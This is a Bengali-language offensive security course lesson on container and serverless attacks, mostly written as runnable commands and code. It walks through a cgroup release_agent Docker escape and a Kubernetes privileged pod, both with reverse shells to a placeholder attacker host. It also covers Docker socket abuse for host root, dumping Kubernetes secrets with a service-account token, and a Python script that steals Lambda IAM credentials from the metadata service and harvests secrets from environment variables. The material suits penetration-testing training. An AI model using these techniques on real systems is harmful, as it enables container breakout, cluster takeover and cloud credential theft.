# ক্লাস ১৪: Container & Serverless Security — Docker Escape, Lambda Attack ☁️

> **লেভেল:** Elite | **পূর্বশর্ত:** Docker, Kubernetes basics, AWS Lambda

---

## 🎯 এই ক্লাসে যা শিখব

- Docker security model ও escape techniques
- Container misconfiguration attacks
- Kubernetes cluster compromise
- Serverless (Lambda/Functions) attacks
- Container image supply chain attacks
- Runtime security detection evasion

---

## 🐳 Docker Security Model

```
Container Isolation:
- Namespaces: PID, NET, MNT, UTS, IPC, USER
- Cgroups: Resource limits
- Capabilities: Reduced privileges
- Seccomp: Syscall filtering
- AppArmor/SELinux: MAC profiles

Escape vectors:
1. Privileged container
2. Mounted Docker socket
3. Mounted host filesystem
4. Dangerous capabilities
5. Kernel exploits (shared kernel)
```

---

## 🔓 Docker Escape Techniques

### Method 1: Privileged Container

```bash
# --privileged flag → সব capabilities + host devices access

# Check: কি privileged?
cat /proc/self/status | grep CapEff
# Full capabilities = 0000003fffffffff

# Release_agent exploit (cgroup v1)
mkdir /tmp/cgrp
mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x

echo 1 > /tmp/cgrp/x/notify_on_release
echo "$(sed -n 's/.*\upperdir=\([^,]*\).*/\1/p' /proc/mounts)/cmd" > /tmp/cgrp/release_agent

# Shell script তৈরি করুন
cat > /cmd << 'EOF'
#!/bin/sh
ps aux > /output 2>&1
EOF
chmod 777 /cmd

# Trigger করুন
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
cat /output  # Host process list!

# Reverse shell version:
cat > /cmd << 'EOF'
#!/bin/sh
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
EOF
```

### Method 2: Docker Socket Mount

```bash
# /var/run/docker.sock mount করা থাকলে

# Check
ls -la /var/run/docker.sock

# নতুন privileged container তৈরি করুন
curl -s --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/create" \
  -H "Content-Type: application/json" \
  -d '{
    "Image": "alpine",
    "Cmd": ["chroot", "/host", "bash"],
    "Binds": ["/:/host"],
    "Privileged": true
  }'

# Container start করুন
CONTAINER_ID="<from above>"
curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/$CONTAINER_ID/start"

# Exec করুন → Host root!
curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/containers/$CONTAINER_ID/exec" \
  -H "Content-Type: application/json" \
  -d '{"Cmd": ["id"], "AttachStdout": true}'
```

### Method 3: Dangerous Capabilities

```bash
# CAP_SYS_ADMIN → নিচের অনেক attacks possible

# CAP_NET_ADMIN + packet socket
# Host network sniff করুন

# CAP_SYS_PTRACE → host process inject করুন
# চেক করুন
cat /proc/self/status | grep Cap
capsh --decode=0000000000003000

# Dangerous caps:
# CAP_SYS_ADMIN, CAP_SYS_PTRACE, CAP_NET_ADMIN
# CAP_SYS_MODULE (kernel module load!)
```

---

## ☸️ Kubernetes Attacks

```bash
# K8s cluster access পেলে কী করবেন?

# 1. Service account token চেক করুন
cat /var/run/secrets/kubernetes.io/serviceaccount/token
KUBE_SA_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)

# 2. API server discover
KUBERNETES_HOST=https://kubernetes.default.svc

# 3. Permissions চেক
curl -s $KUBERNETES_HOST/api/v1/namespaces \
  -H "Authorization: Bearer $KUBE_SA_TOKEN" \
  --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# 4. Secrets dump
curl -s $KUBERNETES_HOST/api/v1/namespaces/default/secrets \
  -H "Authorization: Bearer $KUBE_SA_TOKEN" \
  --cacert /var/run/secrets/kuernetes.io/serviceaccount/ca.crt | \
  python3 -c "import sys,json,base64; data=json.load(sys.stdin); \
  [print(k,base64.b64decode(v).decode()) for s in data['items'] \
  for k,v in s.get('data',{}).items()]"

# 5. Privileged pod তৈরি করুন (cluster takeover)
cat <<EOF | kubectl apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: pwn
  namespace: kube-system
spec:
  hostNetwork: true
  hostPID: true
  hostIPC: true
  containers:
  - name: pwn
    image: ubuntu
    command: ["/bin/bash", "-c", "bash -i >& /dev/tcp/ATTACKER/4444 0>&1"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host-root
  volumes:
  - name: host-root
    hostPath:
      path: /
EOF
```

---

## λ Serverless (AWS Lambda) Attacks

```python
#!/usr/bin/env python3
# Lambda function attack scenarios

# 1. SSRF → IMDS → Lambda credentials
import requests

# Lambda এ SSRF খুঁজুন
ssrf_payload = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# → Lambda execution role name পাবেন

# Credentials fetch করুন
role_name = "lambda-execution-role"  # from above
creds_url = f"http://169.254.169.254/latest/meta-data/iam/security-credentials/{role_name}"
creds = requests.get(creds_url).json()

print(f"AccessKeyId: {creds['AccessKeyId']}")
print(f"SecretAccessKey: {creds['SecretAccessKey']}")
print(f"Token: {creds['Token']}")

# 2. Lambda environment variables dump
env_url = "http://169.254.169.254/latest/meta-data/iam/"
# Environment variables এ secrets থাকতে পারে!
import os
for key, val in os.environ.items():
    if any(word in key.upper() for word in ['KEY', 'SECRET', 'TOKEN', 'PASS', 'DB']):
        print(f"SECRET FOUND: {key}={val}")

# 3. Stolen Lambda credentials ব্যবহার
import boto3

session = boto3.Session(
    aws_access_key_id=creds['AccessKeyId'],
    aws_secret_access_key=creds['SecretAccessKey'],
    aws_session_token=creds['Token']
)

# S3 buckets list করুন
s3 = session.client('s3')
buckets = s3.list_buckets()
for bucket in buckets['Buckets']:
    print(f"[+] Bucket: {bucket['Name']}")

# STS identity চেক
sts = session.client('sts')
identity = sts.get_caller_identity()
print(f"[+] Account: {identity['Account']}")
print(f"[+] ARN: {identity['Arn']}")
```

---

## 🛠️ Container Security Tools

| Tool                            | ব্যবহার                     |
| ------------------------------- | --------------------------- |
| **Trivy**                       | Container image scanning    |
| **Falco**                       | Runtime threat detection    |
| **kube-hunter**                 | K8s pentesting              |
| **CDK (Cloud Development Kit)** | Container escape toolkit    |
| **deepce**                      | Docker privilege escalation |
| **Pacu**                        | AWS pentesting framework    |
| **peirates**                    | K8s attack tool             |

---

## ✅ চেকলিস্ট

- [ ] Docker escape via privileged container করেছি
- [ ] Docker socket mount exploit করেছি
- [ ] K8s service account token দিয়ে API access করেছি
- [ ] K8s secrets dump করেছি
- [ ] Serverless SSRF → IMDS attack বুঝেছি
- [ ] Lambda credentials দিয়ে AWS access করেছি
- [ ] Container image scanning করেছি (trivy)
